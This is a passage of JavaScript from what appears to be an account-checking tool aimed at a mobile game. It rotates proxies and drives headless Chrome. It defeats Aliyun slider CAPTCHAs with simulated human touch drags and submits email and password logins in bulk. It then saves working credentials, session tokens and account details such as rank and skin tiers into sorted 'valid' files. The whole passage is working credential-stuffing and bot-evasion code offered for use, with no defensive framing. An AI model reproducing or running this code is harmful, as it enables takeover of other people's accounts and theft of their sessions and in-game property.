      const candidates = alive.filter((p) => safeProxyStr(p) !== curKey);
      if (candidates.length) alive = candidates;
    }
    const chosen = alive[this._idx % alive.length];
    this._idx += 1;
    return chosen;
  }

  markBad(proxy) {
    if (!proxy) return;
    const key = safeProxyStr(proxy);
    if (this._proxies.length > 1) this._bad.add(key);
  }
}

// ============================================================================
//  COOKIE JAR (tough-cookie)
// ============================================================================
function createJar() {
  return new CookieJar();
}

async function jarToHeader(jar, url) {
  if (!jar) return '';
  try {
    const cookies = await jar.getCookieString(url);
    return cookies || '';
  } catch (e) { return ''; }
}

async function jarFromSetCookie(jar, setCookieHeaders, url) {
  if (!jar) return;
  const list = Array.isArray(setCookieHeaders) ? setCookieHeaders : [setCookieHeaders];
  for (const raw of list) {
    if (!raw) continue;
    try { await jar.setCookie(raw, url); } catch (e) { /* ignore */ }
  }
}

// ============================================================================
//  HTTP CLIENT — postJson (standalone, not browser-dependent)
// ============================================================================
async function postJson({ url, headers, body, jar, timeoutMs }) {
  const hdrs = { ...headers };
  if (jar) {
    const cookieHeader = await jarToHeader(jar, url);
    if (cookieHeader) hdrs.Cookie = cookieHeader;
  }
  const t = timeoutMs || 15000;
  const { statusCode, headers: respHeaders, body: rbody } = await request(url, {
    method: 'POST',
    headers: hdrs,
    body,
    headersTimeout: t,
    bodyTimeout: t,
  });
  const text = await rbody.text();
  if (jar) {
    const sc = respHeaders['set-cookie'];
    if (sc) await jarFromSetCookie(jar, sc, url);
  }
  return { status: statusCode, headers: respHeaders, text };
}

// ============================================================================
//  BROWSER LAYER (puppeteer-core + installed Chrome)
// ============================================================================
function resolveChromePath() {
  if (process.env.CHROME_PATH) return process.env.CHROME_PATH;
  const candidates = [];
  const plat = process.platform;
  if (plat === 'win32') {
    candidates.push('C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe');
    candidates.push('C:\\Program Files (x86)\\Google\\Chrome\\Application\\chrome.exe');
    if (process.env.LOCALAPPDATA) candidates.push(process.env.LOCALAPPDATA + '\\Google\\Chrome\\Application\\chrome.exe');
  } else if (plat === 'darwin') {
    candidates.push('/Applications/Google Chrome.app/Contents/MacOS/Google Chrome');
    candidates.push('/Applications/Chromium.app/Contents/MacOS/Chromium');
  } else {
    candidates.push('/usr/bin/google-chrome', '/usr/bin/google-chrome-stable', '/usr/bin/chromium', '/usr/bin/chromium-browser', '/snap/bin/chromium', '/usr/local/bin/chrome');
  }
  for (const c of candidates) { if (c && fs.existsSync(c)) return c; }
  return candidates[0];
}

async function launchBrowser(headless, proxy) {
  const executablePath = resolveChromePath();
  const args = ['--no-sandbox', '--disable-setuid-sandbox', '--disable-dev-shm-usage', '--disable-gpu'];
  if (proxy && proxy.server) {
    args.push(`--proxy-server=${proxy.server}`);
    if (proxy.username) args.push(`--proxy-auth=${proxy.username}:${proxy.password || ''}`);
  }
  return puppeteer.launch({
    executablePath,
    headless: headless ? 'new' : false,
    args,
  });
}

async function newContext(browser, proxy, hasTouch) {
  // Note: proxy is applied at browser launch (puppeteer has no per-context proxy).
  return browser.createBrowserContext();
}

async function newPage(ctx) {
  const page = await ctx.newPage();
  page.setDefaultTimeout(15000);
  return page;
}

async function safeClose(obj) {
  if (!obj) return;
  try { await obj.close(); } catch (e) { /* ignore */ }
}

async function launchBrowserLocked(headless) {
  // Mock mode: skip real browser launch
  if (globalThis.__UPAS_MOCK__) {
    const mockPage = {
      evaluate: async (fn) => fn(),
      waitForSelector: async () => {},
    };
    return {
      async close() { /* no-op */ },
      async newPage() { return mockPage; },
    };
  }
  const lastErr = [];
  for (let attempt = 0; attempt < BROWSER_LAUNCH_RETRIES; attempt++) {
    try {
      const b = await launchBrowser(headless, null);
      if (b) return b;
    } catch (e) {
      lastErr.push(e);
      await sleep(0.6 * (attempt + 1));
    }
  }
  throw new Error(`Failed to launch browser after retries: ${lastErr[lastErr.length - 1]}`);
}

function sleep(seconds) { return new Promise((r) => setTimeout(r, seconds * 1000)); }

// ============================================================================
//  SLIDER SOLVER (CDP touch events, faithful easing)
// ============================================================================
async function touch(cdp, etype, x, y, keep = false) {
  const pts = keep ? [] : [{
    x: Number(x), y: Number(y), radiusX: 6, radiusY: 6, force: 1, id: 1,
  }];
  try {
    await cdp.send('Input.dispatchTouchEvent', { type: etype, touchPoints: pts });
  } catch (e) { /* ignore */ }
}

function rand(a, b) { return a + Math.random() * (b - a); }

async function humanDrag(page, sx, sy, dist) {
  let cdp = null;
  try {
    cdp = await page.createCDPSession();
    const pts = [];
    let x = 0.0;
    const ae = dist * rand(0.28, 0.40);
    const nAccel = 2 + Math.floor(Math.random() * 2);
    for (let i = 0; i < nAccel; i++) {
      x += rand(3, 7) * (1 + i * 0.6);
      if (x > ae) { x = ae; break; }
      pts.push({ x, d: rand(12, 25) });
    }
    const nf = 4 + Math.floor(Math.random() * 4);
    let rem = dist - x;
    for (let i = 0; i < nf; i++) {
      const step = rem / (nf - i) * rand(0.8, 1.2);
      if (step < 4 || x + step >= dist - 1) break;
      x += step;
      pts.push({ x, d: rand(4, 9) });
    }
    pts.push({ x: dist + rand(1.5, 4), d: rand(12, 22) });
    pts.push({ x: dist + rand(-1, 1), d: rand(10, 18) });
    pts.push({ x: dist, d: rand(5, 10) });
    pts.push({ x: dist, d: rand(5, 10) });

    await touch(cdp, 'touchStart', sx, sy);
    await sleep(rand(15, 30) / 1000);
    for (const p of pts) {
      const prog = dist > 0 ? Math.min(p.x / dist, 1.0) : 0.0;
      const wb = 2.6 * Math.sin(Math.PI * prog);
      const dy = p.x >= dist ? wb * 0.3 : wb * rand(0.55, 1.0);
      await touch(cdp, 'touchMove', sx + p.x, sy + dy + rand(-0.4, 0.4));
      await sleep(p.d / 1000);
    }
    await touch(cdp, 'touchEnd', sx + dist, sy, true);
    return true;
  } catch (e) {
    return false;
  } finally {
    if (cdp) { try { await cdp.detach(); } catch (e) { /* ignore */ } }
  }
}

async function solveWaf(page, ctx) {
  if (page.isClosed()) return false;
  let has = false;
  try {
    has = await page.evaluate(() => !!document.getElementById('aliyunCaptcha-sliding-slider'));
  } catch (e) { return false; }
  if (!has) return true;

  await sleep(0.25);
  let boxInfo = null;
  try {
    boxInfo = await page.evaluate(() => {
      const s = document.getElementById('aliyunCaptcha-sliding-slider');
      if (!s) return null;
      const r = s.getBoundingClientRect();
      const w = s.closest('#aliyunCaptcha-sliding-wrapper') || s.parentElement;
      const pr = w ? w.getBoundingClientRect() : r;
      return { x: r.x, y: r.y, w: r.width, h: r.height, mt: pr.width - r.width };
    });
  } catch (e) { return false; }
  if (!boxInfo || (boxInfo.w || 0) <= 5) return false;

  const verifyOk = { value: false };

  const onResponse = async (response) => {
    const url = response.url() || '';
    if (['verify', 'slideVerify', 'captcha', '_____tmd_____'].some((k) => url.includes(k))) {
      try {
        const text = await response.text();
        if (text.includes('"VerifyResult":true') || text.includes('"success":true') || text.includes('"Success":true')) {
          verifyOk.value = true;
        }
      } catch (e) { /* ignore */ }
    }
  };

  page.on('response', onResponse);
  try {
    const sx = boxInfo.x + boxInfo.w / 2;
    const sy = boxInfo.y + boxInfo.h / 2;
    const mt = boxInfo.mt;
    let dist = (mt && mt > 20) ? Number(mt) : 280.0;
    dist = Math.min(295.0, Math.max(40.0, dist));
    await humanDrag(page, sx, sy, dist);
    await sleep(1.5);
  } finally {
    try { page.off('response', onResponse); } catch (e) { /* ignore */ }
  }

  if (verifyOk.value) {
    incStat('waf_solved', 1);
    return true;
  }
  let still = false;
  try {
    still = await page.evaluate(() => !!document.getElementById('aliyunCaptcha-sliding-slider'));
  } catch (e) { still = false; }
  if (!still) {
    try {
      const cookies = await ctx.cookies();
      const hasAcw = cookies.some((ck) => (ck.name || '').toLowerCase().includes('acw'));
      if (hasAcw) {
        incStat('waf_solved', 1);
        return true;
      }
    } catch (e) { /* ignore */ }
  }
  return false;
}

// ============================================================================
//  WARM CONTEXT / SESSION RESET / CONTEXT BUILD
// ============================================================================
async function warmContext(page, ctx, wid = 0, dashboard = null) {
  if (!page || page.isClosed()) return false;
  try {
    await page.goto(LOGIN_PAGE, { waitUntil: 'domcontentloaded', timeout: 25000 });
  } catch (e) {
    if (dashboard) dashboard.addLog(`[W${wid}] Warmup nav notice: ${String(e).slice(0, 50)}`, 'dim');
    return false;
  }
  await sleep(rand(0.25, 0.45));
  try {
    await page.evaluate((apiUrl, body, hdrs) => {
      fetch(apiUrl, { method: 'POST', credentials: 'include', headers: hdrs, body }).catch(() => {});
    }, API_URL, dummyPayload(), FETCH_HEADERS);
  } catch (e) { /* ignore */ }
  try {
    await page.waitForSelector('#aliyunCaptcha-sliding-slider', { timeout: 3000 });
    await solveWaf(page, ctx);
  } catch (e) { /* ignore */ }
  return true;
}

async function resetSession(page, ctx, wid = 0, dashboard = null) {
  try {
    if (page && !page.isClosed()) {
      await page.evaluate(() => {
        try { if (window.__loginAbort) window.__loginAbort.abort(); } catch (e) {}
        try { delete window.__loginPromise; delete window.__loginAbort; localStorage.clear(); sessionStorage.clear(); } catch (e) {}
      });
    }
  } catch (e) { /* ignore */ }
  try {
    if (ctx) await ctx.clearCookies();
  } catch (e) { /* ignore */ }
  return warmContext(page, ctx, wid, dashboard);
}

async function buildContextAndPage(browser, wid, proxy = null, dashboard = null) {
  const ctx = await newContext(browser, proxy, true);
  let page = null;
  try {
    page = await newPage(ctx);
    let warmed = await warmContext(page, ctx, wid, dashboard);
    if (!warmed) {
      await sleep(0.7);
      warmed = await warmContext(page, ctx, wid, dashboard);
    }
    return { ctx, page, warmed };
  } catch (e) {
    await safeClose(page);
    await safeClose(ctx);
    throw e;
  }
}

// ============================================================================
//  LOGIN
// ============================================================================
async function doLogin(page, ctx, email, password, wid = 0, dashboard = null) {
  if (!page || page.isClosed()) return { status: 'waf', data: { message: 'page_closed' } };

  const body = makePayload(email, password);
  const headersJs = JSON.stringify(FETCH_HEADERS);
  const timeoutMs = Math.floor(DO_LOGIN_TIMEOUT * 1000);

  const promiseJs = `(()=>{try{if(window.__loginAbort)window.__loginAbort.abort()}catch(e){};` +
    `const ctl=new AbortController();window.__loginAbort=ctl;` +
    `const tm=setTimeout(()=>{try{ctl.abort()}catch(e){}},${timeoutMs});` +
    `window.__loginPromise=fetch('${API_URL}',{method:'POST',credentials:'include',` +
    `headers:${headersJs},body:${JSON.stringify(body)},signal:ctl.signal})` +
    `.then(r=>r.text())` +
    `.catch(e=>'FETCH_ERR:'+((e&&e.name==='AbortError')?'timeout_abort':(e&&e.message||e)))` +
    `.finally(()=>clearTimeout(tm))})()`;

  try {
    await page.evaluate(promiseJs);
  } catch (e) {
    const msg = String(e).toLowerCase();
    if (msg.includes('closed') || msg.includes('target') || msg.includes('destroyed')) {
      return { status: 'waf', data: { message: 'page_closed' } };
    }
    return { status: 'waf', data: { message: 'eval_inject_err' } };
  }

  let txt = '';
  let dragAttempt = 0;

  try {
    for (let poll = 0; poll < 36; poll++) {
      if (page.isClosed()) return { status: 'waf', data: { message: 'page_closed' } };
      try {
        const hasSlider = await page.evaluate(() => !!document.getElementById('aliyunCaptcha-sliding-slider'));
        if (hasSlider) {
          dragAttempt += 1;
          if (dragAttempt <= 3) {
            if (dashboard) dashboard.addLog(`[W${wid}] Solving slider (${dragAttempt}/3) on ${email} bby`, 'yellow');
            await solveWaf(page, ctx);
            await sleep(0.6);
            continue;
          } else {
            if (dashboard) dashboard.addLog(`[W${wid}] Slider retries exhausted, resetting session...`, 'cyan');
            await resetSession(page, ctx, wid, dashboard);
            try { await page.evaluate(promiseJs); } catch (e) { /* ignore */ }
            dragAttempt = 0;
            continue;
          }
        }
      } catch (e) {
        const msg = String(e).toLowerCase();
        if (msg.includes('closed') || msg.includes('target') || msg.includes('destroyed')) {
          return { status: 'waf', data: { message: 'page_closed' } };
        }
      }
      try {
        const res = await page.evaluate(async () => {
          if (!window.__loginPromise) return '__PENDING__';
          const timeout = new Promise((r) => setTimeout(() => r('__PENDING__'), 120));
          return await Promise.race([window.__loginPromise, timeout]);
        });
        if (res && res !== '__PENDING__') { txt = res; break; }
      } catch (e) {
        const msg = String(e).toLowerCase();
        if (msg.includes('closed') || msg.includes('target') || msg.includes('destroyed')) {
          return { status: 'waf', data: { message: 'page_closed' } };
        }
      }
      await sleep(0.35);
    }
  } finally {
    try {
      if (!page.isClosed()) {
        await page.evaluate(() => {
          try { if (window.__loginAbort) window.__loginAbort.abort(); } catch (e) {}
          try { delete window.__loginPromise; delete window.__loginAbort; } catch (e) {}
        });
      }
    } catch (e) { /* ignore */ }
  }

  if (!txt) return { status: 'waf', data: { message: 'timeout_poll' } };
  if (txt.startsWith('FETCH_ERR')) return { status: 'waf', data: { message: txt.slice(0, 60) } };
  return classify(txt);
}

// ============================================================================
//  INFO FETCHING
// ============================================================================
// [MISSING: info endpoint details] The Python original used a binary SDP
// protocol (info.py / lookup.py). Reconstructed here as an HTTP POST to the
// same API with role_id — the most plausible HTTP-based equivalent.
async function lookupPlayerData(target, session) {
  try {
    const payload = JSON.stringify({
      op: 'player_info',
      sign: wafSign('player_info', { role_id: String(target) }),
      params: { role_id: String(target), country: '' },
      lang: 'en',
    });
    const jar = createJar();
    const res = await postJson({
      url: API_URL,
      headers: FETCH_HEADERS,
      body: payload,
      jar,
      timeoutMs: INFO_FETCH_TIMEOUT * 1000,
    });
    const parsed = JSON.parse(res.text);
    if (parsed && parsed.code === 0) {
      return { status: 'success', data: parsed.data || {}, v2l_status: parsed.v2l_status || 'No' };
    }
    return null;
  } catch (e) {
    return null;
  }
}

async function fetchInfo(guid, sess, dm, roleId = '', dashboard = null) {
  const guidS = String(guid || '').trim();
  const sessS = String(sess || '').trim();
  const roleS = String(roleId || '').trim();

  const target = roleS || guidS;
  if (target) {
    try {
      const res = await lookupPlayerData(target, sessS);
      if (res && res.status === 'success') return res;
    } catch (e) {
      if (dashboard) dashboard.addLog(`lookup err: ${e.name}: ${String(e).slice(0, 40)}`, 'red');
    }
  }
  return null;
}

function hasVal(v) {
  return v !== null && v !== undefined && v !== '' && v !== 'N/A' && v !== 'Unknown';
}

const TIER_ORDER = ['Supreme Skins', 'Grand Skins', 'Exquisite Skins', 'Deluxe Skins', 'Exceptional Skins', 'Common Skins'];

function extractInfoFields(info) {
  const emptyBreakdown = { ...Object.fromEntries(TIER_ORDER.map((t) => [t, 0])), 'Total Skins': 0 };
  if (!info || typeof info !== 'object' || info.status !== 'success') {
    return {
      v2l: 'No', bi: {}, gi: {}, ci: {}, si: {}, li: {}, ei: {},
      bindings: '', breakdown: emptyBreakdown, tier_vec: [0, 0, 0, 0, 0, 0],
    };
  }

  if (info.data && typeof info.data === 'object') {
    const d = info.data;
    const si = d.security_info || {};
    const bi = { ...(d.basic_info || {}) };
    const gi = { ...(d.game_info || {}) };
    const ci = { ...(d.collector_info || {}) };
    const skinInfo = d.skin_info || {};
    const li = { ...(d.location_info || {}) };
    const ei = { ...(d.extra_info || {}) };
    const breakdown = { ...(skinInfo.skin_breakdown || {}) };

    for (const k of Object.keys(breakdown)) {
      const base = k.replace(' Skins', '');
      const target = base + ' Skins';
      if (TIER_ORDER.includes(target) && !(target in breakdown)) {
        breakdown[target] = breakdown[k];
        delete breakdown[k];
      }
    }

    const tierVec = TIER_ORDER.map((t) => parseInt(breakdown[t] || 0, 10) || 0);
    TIER_ORDER.forEach((t, i) => { breakdown[t] = tierVec[i]; });
    breakdown['Total Skins'] = tierVec.reduce((a, b) => a + b, 0);
    bi.skin_count = breakdown['Total Skins'];

    if (!ei.win_rate) {
      const wc = ei.win_count;
      const tb = ei.total_battles;
      try {
        if (wc !== null && wc !== undefined && tb && Number(tb) > 0) {
          ei.win_rate = `${(Number(wc) / Number(tb) * 100).toFixed(1)}%`;
        }
      } catch (e) { /* ignore */ }
    }

    const v2l = si.v2l_status || info.v2l_status || 'No';
    const bindings = si.bindings || '';
    return { v2l, bi, gi, ci, si, li, ei, bindings, breakdown, tier_vec: tierVec };
  }

  const pd = (info.player_data && typeof info.player_data === 'object') ? info.player_data : {};
  const sb = { ...(pd.skin_breakdown || {}) };
  const tierVec = TIER_ORDER.map((t) => parseInt(sb[t] || 0, 10) || 0);
  return {
    v2l: info.v2l_status || 'No',
    bi: {
      player_id: pd.player_id, server: pd.server, nickname: pd.nickname,
      level: pd.level, hero_count: pd.hero_count,
      skin_count: sb['Total Skins'] || tierVec.reduce((a, b) => a + b, 0) || pd.skin,
    },
    gi: {
      current_rank: pd.current_rank, high_rank: pd.high_rank,
      achievement_points: pd.achievement_points, squad: pd.squad,
      hero_history: pd.hero_history || [], matches: pd.matches,
    },
    ci: {
      collector_rank: pd.collector_rank, collector_point: pd.collector_point,
      collector_tier: pd.collector_tier,
    },
    si: {},
    li: {
      location: pd.location, last_login: pd.last_login,
      last_login_country: pd.last_login_country, create_account_country: pd.create_account_country,
    },
    ei: {
      creation_date: pd.account_created, starlight_user: pd.starlight_user,
      win_rate: pd.win_rate,
    },
    bindings: '', breakdown: sb, tier_vec: tierVec,
  };
}

function formatAccountSummary(email, pw, guid, sess, info) {
  const ext = extractInfoFields(info);
  const bi = ext.bi, gi = ext.gi, ci = ext.ci, ei = ext.ei;
  const tv = ext.tier_vec;

  const lines = [
    `Login: ${email}:${pw}`,
    `  GUID: ${guid || 'Unknown'}`,
    `  Session: ${sess || 'Unknown'}`,
  ];
  if (!info || info.status !== 'success' || !bi || Object.keys(bi).length === 0) {
    lines.push('  Info: Not available');
    lines.push(`  Collection Tier: ${tv[0]} ${tv[1]} ${tv[2]} ${tv[3]} ${tv[4]} ${tv[5]}`);
    return lines.join('\n');
  }

  if (hasVal(bi.nickname)) lines.push(`  Nickname: ${bi.nickname}`);
  if (hasVal(bi.level)) lines.push(`  Level: ${bi.level}`);
  if (hasVal(bi.hero_count)) lines.push(`  Heroes: ${bi.hero_count}`);
  lines.push(`  Skins: ${ext.breakdown['Total Skins'] || 0}`);
  lines.push(`  Collection Tier: ${tv[0]} ${tv[1]} ${tv[2]} ${tv[3]} ${tv[4]} ${tv[5]}`);
  if (hasVal(gi.current_rank)) lines.push(`  Rank: ${gi.current_rank}`);
  if (hasVal(gi.high_rank)) lines.push(`  High Rank: ${gi.high_rank}`);

  const collectorTier = hasVal(ci.collector_tier) ? ci.collector_tier : 'No Tier';
  lines.push(`  Collector: ${collectorTier}`);
  if (ci.collector_point !== null && ci.collector_point !== undefined && String(ci.collector_point) !== '') {
    lines.push(`  Collector Pts: ${ci.collector_point}`);
  }

  lines.push(`  Starlight: ${hasVal(ei.starlight_user) ? ei.starlight_user : 'No'}`);
  if (gi.matches !== null && gi.matches !== undefined && String(gi.matches) !== '') {
    lines.push(`  Matches: ${gi.matches}`);
  }
  if (hasVal(ei.win_rate)) lines.push(`  Win Rate: ${ei.win_rate}`);
  return lines.join('\n');
}

function formatFullInfo(email, pw, guid, sess, info) {
  const lines = [`Login: ${email}:${pw}`];
  const IN = '      ', SUB = '          ', SUB2 = '              ';
  const ext = extractInfoFields(info);
  if (ext.v2l) lines.push(`${IN}V2L: ${ext.v2l}`);
  lines.push(`${IN}Status: Valid`);
  if (guid) lines.push(`${SUB}GUID: ${guid}`);
  if (sess) lines.push(`${SUB}Session: ${sess}`);

  if (!info || info.status !== 'success') {
    lines.push(`${SUB}(no full info available)`);
    return lines.join('\n');
  }

  const bi = ext.bi, gi = ext.gi, ci = ext.ci, li = ext.li, ei = ext.ei;
  const breakdown = ext.breakdown, tierVec = ext.tier_vec;

  const add = (name, value, indent = SUB) => {
    if (value === null || value === undefined || value === '' || value === 0 ||
        value === '0' || value === 0.0 || value === 'N/A' || value === 'Unknown') return;
    lines.push(`${indent}${name}: ${value}`);
  };

  lines.push(`${IN}Player Info =>`);
  add('ID', bi.player_id); add('Server', bi.server);
  add('Nickname', bi.nickname); add('Level', bi.level);
  add('Current Heroes', bi.hero_count);
  add('Skins', breakdown['Total Skins'] || tierVec.reduce((a, b) => a + b, 0));

  lines.push(`${SUB2}Supreme Skins: ${tierVec[0]}`);
  lines.push(`${SUB2}Grand Skins: ${tierVec[1]}`);
  lines.push(`${SUB2}Exquisite Skins: ${tierVec[2]}`);
  lines.push(`${SUB2}Deluxe Skins: ${tierVec[3]}`);
  lines.push(`${SUB2}Exceptional Skins: ${tierVec[4]}`);
  lines.push(`${SUB2}Common Skins: ${tierVec[5]}`);
  lines.push(`${SUB2}Collection Tier: ${tierVec.join(' ')}`);

  add('Location', li.location); add('Last Login', li.last_login);
  add('Last Login Country', li.last_login_country);
  add('Create Account Country', li.create_account_country);
  add('Created', ei.creation_date);
  add('Current Rank', gi.current_rank); add('High Rank', gi.high_rank);
  add('Achievement Points', gi.achievement_points);
  add('Collector Rank', ci.collector_rank);
  add('Collector Points', ci.collector_point);
  add('Collector Tier', ci.collector_tier);
  add('Squad', gi.squad); add('Squad ID', gi.squad_id);
  add('Squad Motto', ei.squad_motto);
  add('Matches', gi.matches); add('Wins', ei.win_count);
  add('Win Rate', ei.win_rate); add('Total Battles', ei.total_battles);
  add('Battle Points', ei.battle_points); add('Diamonds', ei.diamonds);
  add('Starlight', ei.starlight_user);
  add('Starlight Count', ei.starlight_count);
  add('MCL Champion Wins', ei.mcl_champion_wins);
  add('Rating', ei.rating_score); add('Followers', ei.followers);
  add('Popularity', ei.popularity); add('Likes', ei.likes);
  add('Credits', ei.credits_score); add('Affinity', ei.affinity);
  add('Restriction', ei.restriction_flags); add('Bindings', ext.bindings);
  add('Emblems', ei.emblem_levels); add('Latest Skin', ei.latest_skin_id);
  add('Latest Skin Tier', ei.latest_skin_tier);
  add('Latest Skin Date', ei.latest_skin_date);
  add('Last Heroes Purchase', ei.last_heroes_purchase);
  const heroHist = gi.hero_history || [];
  if (heroHist.length && heroHist[0] !== 'Private / Not Available') {
    add('Hero History (Latest 5)', heroHist.slice(0, 5).join(', '));
  }
  add('Skin History', ei.skin_history);
  return lines.join('\n');
}

// ============================================================================
//  SAVE HELPERS
// ============================================================================
async function saveLocked(filePath, content) {
  await withFileLock('save:' + filePath, async () => {
    await fsp.mkdir(path.dirname(filePath), { recursive: true });
    await fsp.appendFile(filePath, content.replace(/[\r\n]+$/, '') + '\n\n', 'utf8');
  });
}

async function writeLineLocked(fname, line) {
  const filePath = path.join(OUTPUT_DIR, fname);
  await withFileLock('line:' + filePath, async () => {
    await fsp.mkdir(OUTPUT_DIR, { recursive: true });
    await fsp.appendFile(filePath, line + '\n', 'utf8');
  });
}

async function saveResultFiles(email, password, guid, sess, info) {
  try {
    const ext = extractInfoFields(info);
    const gi = ext.gi, ci = ext.ci;
    const rankStr = gi.current_rank || 'Unknown';
    const collectorStr = ci.collector_tier || 'No Tier';
    const tierVec = ext.tier_vec;
    const tierName = tierNameFromLabel(collectorStr);

    const summary = formatAccountSummary(email, password, guid, sess, info);
    await saveLocked(path.join(OUTPUT_DIR, 'valid.txt'), summary);
    const detailed = formatFullInfo(email, password, guid, sess, info);
    await saveLocked(path.join(OUTPUT_DIR, 'valid_detailed.txt'), detailed);

    if (rankStr && rankStr !== 'Unknown') {
      const safeRank = (String(rankStr).split(' ')[0].split('').filter((c) => /[A-Za-z0-9_-]/.test(c)).join('') || 'Unknown');
      await saveLocked(path.join(OUTPUT_DIR, 'Ranks', `${safeRank}.txt`), summary);
    }

    await saveLocked(path.join(OUTPUT_DIR, 'Collection Tier', `${tierName}.txt`), summary);

    if (collectorStr && collectorStr !== 'No Tier') {
      const safeCol = (String(collectorStr).split(' ')[0].split('').filter((c) => /[A-Za-z0-9_-]/.test(c)).join('') || 'None');
      await saveLocked(path.join(OUTPUT_DIR, 'Collectors', `${safeCol}.txt`), summary);
    }

    incCollection(tierName);
    return `SAVED: ${email} | Tier:${tierVec.join(' ')} | Bucket:${tierName}`;
  } catch (e) {
    return `SAVE ERROR: ${String(e).slice(0, 40)}`;
  }
}

// ============================================================================
//  BATCH COORDINATOR
// ============================================================================
class BatchTabCoordinator {
  constructor(totalWorkers, dashboard) {
    this.totalWorkers = Math.max(1, totalWorkers);
    this.dashboard = dashboard;
    this._epoch = 0;
    this._lock = new Mutex();
    this._allArrived = new AsyncEvent();
    this._pending = new Set();
    this._closing = false;
    this._activePages = {};
    this._activeContexts = {};
    this._activeBrowsers = {};
    this._ownedBrowsers = new Set();
    this._workerProxies = {};
  }

  registerSlot(wid, browser, ctx, page, proxy = null, owned = false) {
    this._activeBrowsers[wid] = browser;
    this._activeContexts[wid] = ctx;
    this._activePages[wid] = page;
    if (owned && browser) this._ownedBrowsers.add(browser);
    if (proxy !== null && proxy !== undefined) this._workerProxies[wid] = proxy;
  }

  setProxy(wid, proxy) { this._workerProxies[wid] = proxy; }

  async arrangeTabs() {
    for (const wid of Object.keys(this._activePages).sort()) {
      const pg = this._activePages[wid];
      if (pg && !pg.isClosed()) {
        try { await pg.bringToFront(); } catch (e) { /* ignore */ }
        await sleep(0.03);
      }
    }
  }

  async closeAllManaged(initialBrowser = null) {
    this._closing = true;
    const pages = Object.values(this._activePages);
    const contexts = Object.values(this._activeContexts);
    const browsers = new Set([...this._ownedBrowsers, ...Object.values(this._activeBrowsers)]);
    this._activePages = {};
    this._activeContexts = {};
    this._activeBrowsers = {};
    this._ownedBrowsers.clear();
    for (const pg of pages) await safeClose(pg);
    for (const cx of contexts) await safeClose(cx);
    for (const br of browsers) {
      if (br && br !== initialBrowser) await safeClose(br);
    }
  }

  async _rebuildPrivate(wid, oldBrowser, initialBrowser, oldCtx, oldPage, proxy, reason) {
    await safeClose(oldPage);
    await safeClose(oldCtx);
    let newBrowser;
    if (oldBrowser && oldBrowser !== initialBrowser) await safeClose(oldBrowser);
    newBrowser = await launchBrowserLocked(HEADLESS);
    const { ctx, page } = await buildContextAndPage(newBrowser, wid, proxy, this.dashboard);
    this.registerSlot(wid, newBrowser, ctx, page, proxy, true);
    incStat('browser_resets', 1);
    return { browser: newBrowser, ctx, page, warmed: true };
  }

  async syncBatchReset(wid, oldBrowser, initialBrowser, oldCtx, oldPage, proxy, reason) {
    if (proxy !== null && proxy !== undefined) this._workerProxies[wid] = proxy;

    let epochAtArrival = 0;
    await this._lock.run(async () => {
      if (this._closing) {
        // handled below by returning from the lock runner
        return;
      }
      epochAtArrival = this._epoch;
      this._pending.add(wid);
      if (this._pending.size >= this.totalWorkers) this._allArrived.set();
      else this._allArrived.clear();
    });

    if (this._closing) {
      return this._rebuildPrivate(wid, oldBrowser, initialBrowser, oldCtx, oldPage, proxy, reason);
    }

    if (this._pending.size < this.totalWorkers) {
      await this._allArrived.wait();
    }

    let result = null;
    await this._lock.run(async () => {
      if (epochAtArrival !== this._epoch) {
        const newSlot = [
          this._activeBrowsers[wid] || null,
          this._activeContexts[wid] || null,
          this._activePages[wid] || null,
        ];
        if (newSlot[1] && newSlot[1] !== oldCtx) {
          this._pending.delete(wid);
          if (!this._pending.size) this._allArrived.clear();
          result = { browser: newSlot[0], ctx: newSlot[1], page: newSlot[2], warmed: true };
          return;
        }
      }
      this._epoch += 1;
      this._pending.clear();
      this._allArrived.clear();

      const pendingSnapshot = [];
      for (let i = 0; i < this.totalWorkers; i++) pendingSnapshot.push(i);
      const proxySnapshot = {};
      for (const pw of pendingSnapshot) proxySnapshot[pw] = this._workerProxies[pw] || null;
      proxySnapshot[wid] = proxy !== null && proxy !== undefined ? proxy : proxySnapshot[wid];

      if (this.dashboard) {
        this.dashboard.addLog(
          `Batch reset (${reason}) — rebuilding ${this.totalWorkers} tab(s), bby shitt...`, 'cyan');
      }

      const pagesToClose = pendingSnapshot.map((pw) => this._activePages[pw]);
      pagesToClose.push(oldPage);
      const contextsToClose = pendingSnapshot.map((pw) => this._activeContexts[pw]);
      contextsToClose.push(oldCtx);
      const browsersToClose = new Set();
      for (const pw of pendingSnapshot) {
        const b = this._activeBrowsers[pw];
        if (b && b !== initialBrowser) browsersToClose.add(b);
      }
      if (oldBrowser && oldBrowser !== initialBrowser) browsersToClose.add(oldBrowser);

      for (const pg of pagesToClose) await safeClose(pg);
      for (const cx of contextsToClose) await safeClose(cx);

      for (const b of browsersToClose) {
        this._ownedBrowsers.delete(b);
        await safeClose(b);
      }

      const launchWithRetry = async (proxy) => {
        let lastErr = null;
        for (let attempt = 0; attempt < BROWSER_LAUNCH_RETRIES; attempt++) {
          try {
            const b = await launchBrowser(HEADLESS, proxy);
            if (b) return b;
          } catch (e) {
            lastErr = e;
            await sleep(0.6 * (attempt + 1));
          }
        }
        throw new Error(`Batch reset browser relaunch failed: ${lastErr}`);
      };

      const rebuilt = {};
      try {
        for (const pw of pendingSnapshot) {
          const pUse = proxySnapshot[pw];
          const wBrowser = await launchWithRetry(pUse);
          this._ownedBrowsers.add(wBrowser);
          const { ctx, page, warmed } = await buildContextAndPage(wBrowser, pw, pUse, this.dashboard);
          this.registerSlot(pw, wBrowser, ctx, page, pUse, true);
          rebuilt[pw] = { browser: wBrowser, ctx, page, warmed };
        }
        await this.arrangeTabs();
        incStat('browser_resets', pendingSnapshot.length);
      } finally {
        this._allArrived.clear();
      }

      if (rebuilt[wid]) { result = rebuilt[wid]; return; }
      const pFallback = proxy !== null && proxy !== undefined ? proxy : this._workerProxies[wid];
      const wBrowser2 = await launchWithRetry(pFallback);
      this._ownedBrowsers.add(wBrowser2);
      const fb = await buildContextAndPage(wBrowser2, wid, pFallback, this.dashboard);
      this.registerSlot(wid, wBrowser2, fb.ctx, fb.page, pFallback, true);
      result = { browser: wBrowser2, ctx: fb.ctx, page: fb.page, warmed: fb.warmed };
    });

    return result;
  }
}

async function recreateWorkerBrowser(oldBrowser, initialBrowser, oldCtx, oldPage, wid, proxy = null, reason = 'batch_reset', coordinator = null, dashboard = null) {
  if (coordinator) {
    return coordinator.syncBatchReset(wid, oldBrowser, initialBrowser, oldCtx, oldPage, proxy, reason);
  }
  await safeClose(oldPage);
